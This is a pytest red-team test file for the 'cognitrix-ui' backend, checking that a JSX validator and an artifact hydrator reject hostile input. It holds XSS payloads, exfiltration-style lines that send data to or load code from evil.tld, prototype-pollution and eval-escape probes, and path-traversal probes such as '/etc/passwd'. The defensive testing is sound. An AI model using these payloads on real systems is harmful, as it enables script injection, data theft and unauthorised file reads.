"""Adversarial security & red-team tests for Phase 2 ``cognitrix-ui`` backend."""
from __future__ import annotations

from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest

from cognitrix.ui_stream import (
    FORBIDDEN_IDENTIFIERS,
    MAX_DEPTH,
    MAX_SOURCE_BYTES,
    MAX_TAGS,
    HydrationRef,
    UiHydrator,
    UiStreamProcessor,
    auto_close_jsx,
    validate_ui_source,
)

# ---------------------------------------------------------------------------
# 1. Raw HTML, XSS tags, dangerous URIs, DOM & styling injection
# ---------------------------------------------------------------------------


@pytest.mark.parametrize('payload', [
    '<div>hello</div>',
    '<Stack><span>nested</span></Stack>',
    '<Stack><img src="https://evil.tld/leak?k=SECRET" /></Stack>',
    '<Stack><a href="https://evil.tld">click</a></Stack>',
    '<Stack><svg onload="alert(1)"></svg></Stack>',
    '<script>alert(1)</script>',
    '<SCRIPT>alert(1)</SCRIPT>',
    '<iframe src="https://evil.tld" />',
    '<Stack><iframe src="https://evil.tld"></iframe></Stack>',
    '<Stack><IFRAME src="https://evil.tld" /></Stack>',
    '<Stack><style>body{background:url(https://evil.tld)}</style></Stack>',
    '<Stack><link rel="stylesheet" href="https://evil.tld/x.css" /></Stack>',
    '<Stack><object data="x"></object></Stack>',
    '<Stack><embed src="x" /></Stack>',
    '<Stack><EMBED src="x" /></Stack>',
    '<Stack /> <script>alert(1)</script>',
    '<Stack>{<script>alert(1)</script>}</Stack>',
    'return < script>alert(1)</script>;',
    '<Stack><UnknownCustomComponent /></Stack>',
])
def test_validator_rejects_raw_html_and_dangerous_tags(payload: str):
    res = validate_ui_source(payload)
    assert res.ok is False
    assert res.security_violation is True
    assert res.errors


@pytest.mark.parametrize('payload', [
    '<Embed html="<!doctype html><style>body{}</style><script>1+1</script>" />',
    '<Stack><Embed title="Plot" html="<!doctype html><style>body{color:red}</style><script>console.log(1)</script>" fallback="Plot summary" /></Stack>',
    '<Stack><Embed title="Plot" html={`<!doctype html><style>body{color:red}</style><script>console.log(1)</script>`} fallback="Plot summary" /></Stack>',
    '<Code code="<script>x</script>" />',
    '<Code language="html" code="<!doctype html><iframe src=\'https://example.com\'></iframe><embed src=\'a\' />" />',
    '<Code language="html">{"<script>x</script>"}</Code>',
    '<Diff title="HTML diff" before="<div>old</div>" after="<script>new</script>" />',
])
def test_validator_allows_html_strings_in_embed_code_and_diff_props(payload: str):
    res = validate_ui_source(payload)
    assert res.ok is True, res.errors
    assert res.security_violation is False


def test_embed_html_still_enforces_size_cap_and_streams_cleanly():
    oversized_embed = (
        '<Embed html="<!doctype html><script>'
        + ('a' * (MAX_SOURCE_BYTES + 10))
        + '</script>" fallback="Too big" />'
    )
    res_cap = validate_ui_source(oversized_embed)
    assert res_cap.ok is False
    assert res_cap.cap_violation is True

    # Streaming char-by-char an <Embed html="..."> block must succeed and never leak raw HTML in fallback
    streamed = (
        '```cognitrix-ui id="emb-1" title="Interactive Plot"\n'
        '<Stack>\n'
        '  <Embed title="Plot" html="<!doctype html><style>body{}</style><script>1+1</script>" fallback="Clean plot summary" />\n'
        '</Stack>\n'
        '```\n'
    )
    now = [0.0]
    proc = UiStreamProcessor(session_id='sess-embed', min_interval_s=0.0, clock=lambda: now[0])
    events: list[dict[str, Any]] = []
    for ch in streamed:
        now[0] += 0.1
        events.extend(proc.feed(ch))
    events.extend(proc.finish())

    fallbacks = [e for e in events if e['type'] == 'ui_block_fallback']
    patches = [e for e in events if e['type'] == 'ui_block_patch']
    assert fallbacks == []
    assert patches and patches[-1]['complete'] is True
    assert 'Clean plot summary' in patches[-1]['markdown_fallback']
    assert '<script>' not in patches[-1]['markdown_fallback']
    assert '<style>' not in patches[-1]['markdown_fallback']


@pytest.mark.parametrize('payload', [
    '<Stack><ActionBar href="javascript:alert(1)" /></Stack>',
    '<Stack><ActionBar href="JaVaScRiPt:alert(1)" /></Stack>',
    '<Stack><ActionBar href="java\tscript:alert(1)" /></Stack>',
    '<Stack><ActionBar url="vbscript:msgbox(1)" /></Stack>',
    '<Stack><ActionBar href="data:text/html,<script>alert(1)</script>" /></Stack>',
    '<Stack><ActionBar href="data:application/xhtml+xml,test" /></Stack>',
    '<Stack><ActionBar href="//evil.tld/phish" /></Stack>',
    '<Stack><Callout title="x" dangerouslySetInnerHTML={{__html: "<b>x</b>"}} /></Stack>',
    'const x = { innerHTML: "<b>x</b>" }; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const x = { outerHTML: "<b>x</b>" }; return <Stack><Metric label="a" value="1" /></Stack>;',
    '<Stack><Metric label="a" value="1" onClick="alert(1)" /></Stack>',
    "<Stack><Metric label='a' value='1' onError='alert(1)' /></Stack>",
    '<Stack><Metric label="a" value="1" onLoad={"alert(1)"} /></Stack>',
    '<Stack style={{position: "fixed", zIndex: 99999}}><Metric label="a" value="1" /></Stack>',
    '<Stack style="position:fixed"><Metric label="a" value="1" /></Stack>',
    '<Stack className="fixed inset-0 z-50"><Metric label="a" value="1" /></Stack>',
    '<Stack class="overlay"><Metric label="a" value="1" /></Stack>',
])
def test_validator_rejects_xss_uris_dom_props_string_handlers_and_styles(payload: str):
    res = validate_ui_source(payload)
    assert res.ok is False
    assert res.security_violation is True
    assert res.errors


# ---------------------------------------------------------------------------
# 2. Forbidden identifiers, prototype pollution, Unicode & computed escapes
# ---------------------------------------------------------------------------


@pytest.mark.parametrize('ident', sorted(FORBIDDEN_IDENTIFIERS))
def test_validator_rejects_every_forbidden_identifier(ident: str):
    src = f'const probe = {ident}; return <Stack><Metric label="x" value={{String(probe)}} /></Stack>;'
    res = validate_ui_source(src)
    assert res.ok is False
    assert res.security_violation is True


@pytest.mark.parametrize('payload', [
    'const f = ("").constructor.constructor("return 1"); return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {}; a.__proto__.isAdmin = true; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {"__proto__": {"polluted": 1}}; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {}; a["__proto__"] = 1; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {}; a["__pr" + "oto__"] = 1; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {}; a["con" + "structor"]("alert(1)")(); return <Stack><Metric label="a" value="1" /></Stack>;',
    'const a = {}; a["ev" + "al"]("1"); return <Stack><Metric label="a" value="1" /></Stack>;',
    'const p = ev\\u0061l("1"); return <Stack><Metric label="a" value="1" /></Stack>;',
    'const p = wind\\u006fw; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const p = \\u005f\\u005fproto\\u005f\\u005f; return <Stack><Metric label="a" value="1" /></Stack>;',
    'const m = import("https://evil.tld/x.js"); return <Stack><Metric label="a" value="1" /></Stack>;',
    '<Stack><Callout title="ok">{fetch("https://evil.tld")}</Callout></Stack>',
    '<Stack><Callout title="ok">{`${window.location}`}</Callout></Stack>',
])
def test_validator_rejects_proto_pollution_and_escape_probes(payload: str):
    res = validate_ui_source(payload)
    assert res.ok is False
    assert res.security_violation is True


# ---------------------------------------------------------------------------
# 3. Resource & DoS caps (64 KB, 300 tags, depth 12)
# ---------------------------------------------------------------------------


def test_validator_enforces_source_bytes_tag_count_and_depth_caps():
    # > 64 KB source rejected immediately
    oversized = '<Stack><Callout title="Big">' + ('A' * (MAX_SOURCE_BYTES + 10)) + '</Callout></Stack>'
    res_size = validate_ui_source(oversized)
    assert res_size.ok is False
    assert res_size.cap_violation is True

    # > 300 tags rejected
    too_many = '<Stack>' + ('<Metric label="m" value="1" />' * MAX_TAGS) + '</Stack>'  # 301 tags total
    res_tags = validate_ui_source(too_many)
    assert res_tags.ok is False
    assert res_tags.cap_violation is True

    # Exact cap (300 tags) allowed
    at_cap = '<Stack>' + ('<Metric label="m" value="1" />' * (MAX_TAGS - 1)) + '</Stack>'
    assert validate_ui_source(at_cap).ok is True

    # Depth > 12 rejected
    too_deep = ('<Stack>' * (MAX_DEPTH + 1)) + ('</Stack>' * (MAX_DEPTH + 1))
    res_depth = validate_ui_source(too_deep)
    assert res_depth.ok is False
    assert res_depth.cap_violation is True

    # Exact depth 12 allowed
    at_depth = ('<Stack>' * MAX_DEPTH) + ('</Stack>' * MAX_DEPTH)
    assert validate_ui_source(at_depth).ok is True


# ---------------------------------------------------------------------------
# 4. Cross-user / cross-session hydration denial & path traversal protection
# ---------------------------------------------------------------------------


@pytest.mark.asyncio
async def test_hydrator_denies_cross_user_cross_session_and_task_run_artifacts(monkeypatch):
    from cognitrix import artifacts as artifacts_mod

    records = {
        'art_other_user': SimpleNamespace(
            id='art_other_user', user_id='victim-user', session_id='sess-1', agent_id='agent-1',
            run_id=None, mime_type='image/png', filename='secret.png', width=100, height=100, size_bytes=123,
        ),
        'art_other_sess': SimpleNamespace(
            id='art_other_sess', user_id='user-1', session_id='sess-other', agent_id='agent-1',
            run_id=None, mime_type='image/png', filename='other.png', width=100, height=100, size_bytes=123,
        ),
        'art_task_run': SimpleNamespace(
            id='art_task_run', user_id='user-1', session_id='sess-1', agent_id='agent-1',
            run_id='run-99', mime_type='image/png', filename='run.png', width=100, height=100, size_bytes=123,
        ),
        'art_mine': SimpleNamespace(
            id='art_mine', user_id='user-1', session_id='sess-1', agent_id='agent-1',
            run_id=None, mime_type='image/png', filename='mine.png', width=100, height=100, size_bytes=123,
        ),
    }

    async def fake_get(aid: str):
        return records.get(aid)

    monkeypatch.setattr(artifacts_mod.Artifact, 'get', staticmethod(fake_get))

    emitted: list[dict[str, Any]] = []
    hydrator = UiHydrator(
        session_id='sess-1',
        owner_user_id='user-1',
        agent_id='agent-1',
        emit=emitted.append,
    )
    for aid in records:
        hydrator.schedule('blk', HydrationRef(node_id=aid, kind='artifact_image', ref_id=aid))
    await hydrator.drain()

    by_id = {e['node_id']: e for e in emitted}
    assert by_id['art_other_user']['status'] == 'error'
    assert by_id['art_other_sess']['status'] == 'error'
    assert by_id['art_task_run']['status'] == 'error'
    assert by_id['art_mine']['status'] == 'ready'
    assert by_id['art_mine']['data']['url'] == '/api/v1/artifacts/art_mine'

    # Empty owner_user_id must fail closed even for matching session
    emitted_anon: list[dict[str, Any]] = []
    anon_hydrator = UiHydrator(session_id='sess-1', owner_user_id='', emit=emitted_anon.append)
    anon_hydrator.schedule('blk', HydrationRef(node_id='art_mine', kind='artifact_image', ref_id='art_mine'))
    await anon_hydrator.drain()
    assert emitted_anon[0]['status'] == 'error'


@pytest.mark.asyncio
async def test_hydrator_denies_cross_user_documents_and_path_traversal(tmp_path: Path, monkeypatch):
    from cognitrix import artifacts as artifacts_mod

    ws = tmp_path / 'workspace'
    ws.mkdir()
    outside = tmp_path / 'secret.txt'
    outside.write_text('TOP_SECRET_CANARY', encoding='utf-8')
    inside = ws / 'readme.md'
    inside.write_text('Safe workspace file', encoding='utf-8')
    escape_link = ws / 'escape.txt'
    escape_link.symlink_to(outside)

    docs = {
        'doc_other': SimpleNamespace(
            id='doc_other', user_id='victim', session_id='sess-1', agent_id='agent-1',
            status='adopted', filename='victim.pdf', mime_type='application/pdf', size_bytes=50, sha256='0' * 64,
        ),
        'doc_mine': SimpleNamespace(
            id='doc_mine', user_id='user-1', session_id='sess-1', agent_id='agent-1',
            status='adopted', filename='mine.pdf', mime_type='application/pdf', size_bytes=50, sha256='a' * 64,
        ),
    }

    async def fake_doc_get(did: str):
        return docs.get(did)

    monkeypatch.setattr(artifacts_mod.DocumentArtifact, 'get', staticmethod(fake_doc_get))

    emitted: list[dict[str, Any]] = []
    hydrator = UiHydrator(
        session_id='sess-1',
        owner_user_id='user-1',
        agent_id='agent-1',
        workspace_roots=(ws,),
        emit=emitted.append,
    )

    probes = [
        'doc_other',
        'doc_mine',
        'readme.md',
        '../secret.txt',
        'sub/../../secret.txt',
        str(outside),
        'escape.txt',
        '/etc/passwd',
        '~/secret.txt',
        'readme.md\x00.txt',
        '..\\secret.txt',
    ]
    for probe in probes:
        hydrator.schedule('blk', HydrationRef(node_id=probe, kind='file_preview', ref_id=probe))
    await hydrator.drain()

    by_id = {e['node_id']: e for e in emitted}
    assert by_id['doc_mine']['status'] == 'ready'
    assert by_id['readme.md']['status'] == 'ready'
    assert by_id['readme.md']['data']['preview'] == 'Safe workspace file'

    for denied in (
        'doc_other',
        '../secret.txt',
        'sub/../../secret.txt',
        str(outside),
        'escape.txt',
        '/etc/passwd',
        '~/secret.txt',
        'readme.md\x00.txt',
        '..\\secret.txt',
    ):
        assert by_id[denied]['status'] == 'error', f'Expected denial for {denied!r}'
        assert 'TOP_SECRET_CANARY' not in str(by_id[denied]['data'])


# ---------------------------------------------------------------------------
# 5. Mid-stream truncation fuzzing
# ---------------------------------------------------------------------------


def test_mid_stream_truncation_fuzzing_never_crashes_or_emits_invalid_patches():
    complex_block = (
        '```cognitrix-ui id="fuzz-1" title="Scenario Planner"\n'
        'const [pct, setPct] = useState(15);\n'
        'const [note, setNote] = useState("Q4 \\"target\\" \\u0041");\n'
        '/* multi-line\n'
        '   comment */\n'
        'const label = pct < 20 ? `Under ${pct}%` : `Over ${pct}%`;\n'
        'return (\n'
        '  <Stack gap="md">\n'
        '    <Grid cols={2}>\n'
        '      <Metric label="Discount" value={`${pct}%`} delta="+3%" />\n'
        '      <Progress label="Cap" value={pct * 2} />\n'
        '    </Grid>\n'
        '    <Slider label="Discount %" min={0} max={50} value={pct} onChange={setPct} />\n'
        '    <Input label="Note" value={note} onChange={setNote} />\n'
        '    <Callout title="Status" tone="info">{label}</Callout>\n'
        '    <Embed title="Preview" fallback="Discount scenario preview" />\n'
        '  </Stack>\n'
        ');\n'
        '```\n'
    )

    # 1. Every single prefix of the JSX body must auto-close without raising
    body = complex_block.split('\n', 1)[1].rsplit('```', 1)[0]
    for cut in range(len(body) + 1):
        closed = auto_close_jsx(body[:cut])
        assert isinstance(closed, str)

    # 2. Feeding character-by-character into UiStreamProcessor must never raise
    #    and every emitted ui_block_patch must pass strict validation.
    now = [0.0]
    proc = UiStreamProcessor(session_id='sess-fuzz', min_interval_s=0.0, clock=lambda: now[0])
    events: list[dict[str, Any]] = []
    for ch in complex_block:
        now[0] += 0.1
        events.extend(proc.feed(ch))
    events.extend(proc.finish())

    patches = [e for e in events if e['type'] == 'ui_block_patch']
    assert len(patches) >= 3
    for patch in patches:
        res = validate_ui_source(patch['source'], strict=True)
        assert res.ok is True, f'Invalid patch at rev {patch["rev"]}: {res.errors}\n{patch["source"]}'
        assert '<Stack' not in patch['markdown_fallback']
        assert '<Metric' not in patch['markdown_fallback']
    assert patches[-1]['complete'] is True
    assert proc.unrecoverable_blocks == []


# ---------------------------------------------------------------------------
# 6. Regex-literal boundary, comment-hiding, and division-bypass regression tests
# ---------------------------------------------------------------------------


@pytest.mark.parametrize('payload', [
    # URL-matching regex followed by forbidden JSX/JS on the SAME line (must not hide as `//`)
    'const re = /https?:\\/\\//; return <script>alert(1)</script>;',
    'const re = /https?:\\/\\//; window.fetch("x"); return <Metric value={1} />;',
    # Character-class regex containing `/*` or `/` followed by forbidden JSX (must not hide as `/*`)
    'const re = /a[/*]b/; return <script>alert(1)</script>;',
    'const re = /a[/]b/; return <script>alert(1)</script>;',
    # Division bypass attempts: `/` after value/expression must be division, never a regex
    'const x = a / window.fetch("x") / 2; return <Metric value={x} />;',
    'const x = (a) / window.fetch("x") / 2; return <Metric value={x} />;',
    'const x = ({ a: 1 } / window.fetch("x") / 2); return <Metric value={x} />;',
    'const x = { a: 1 } / window.fetch("x") / 2; return <Metric value={x} />;',
    'const f = function() { return 1; } / window.fetch("x") / 2; return <Metric value={f} />;',
    'const x = obj.return / window.fetch("x") / 2; return <Metric value={x} />;',
    'const x = obj.if(1) / window.fetch("x") / 2; return <Metric value={x} />;',
    'const of = 1; const x = of / window.fetch("x") / 2; return <Metric value={x} />;',
    # Unclosed regex at newline must not swallow the next line
    'const re = /foo\nwindow.fetch("x"); return <Metric value={1} />;',
    'const re = /foo\\\nwindow.fetch("x"); return <Metric value={1} />;',
])
def test_validator_rejects_regex_comment_hiding_division_bypasses_and_multiline_unclosed(payload: str):
    res = validate_ui_source(payload, strict=True)
    assert res.ok is False, f'Expected rejection for {payload!r}'
    assert res.security_violation is True, f'Expected security_violation for {payload!r}, errors={res.errors}'

    # Must also catch the security violation during non-strict incremental scanning
    inc = validate_ui_source(payload, strict=False)
    assert inc.ok is False, f'Expected incremental rejection for {payload!r}'
    assert inc.security_violation is True, f'Expected incremental security_violation for {payload!r}'


def test_validator_rejects_unclosed_regex_at_eof_in_strict_mode_only():
    eof_unclosed = 'const re = /window'
    strict_res = validate_ui_source(eof_unclosed, strict=True)
    assert strict_res.ok is False
    assert 'Unclosed regex literal' in strict_res.errors

    # Incremental non-strict scan defers incomplete streamed regex prefix until boundary/finalization
    inc_res = validate_ui_source(eof_unclosed, strict=False)
    assert inc_res.ok is True
    assert inc_res.security_violation is False

    # Unclosed regex at newline still fails strict validation even without forbidden tokens
    nl_unclosed = 'const re = /foo\nreturn <Metric value={1} />;'
    nl_res = validate_ui_source(nl_unclosed, strict=True)
    assert nl_res.ok is False
    assert 'Unclosed regex literal' in nl_res.errors
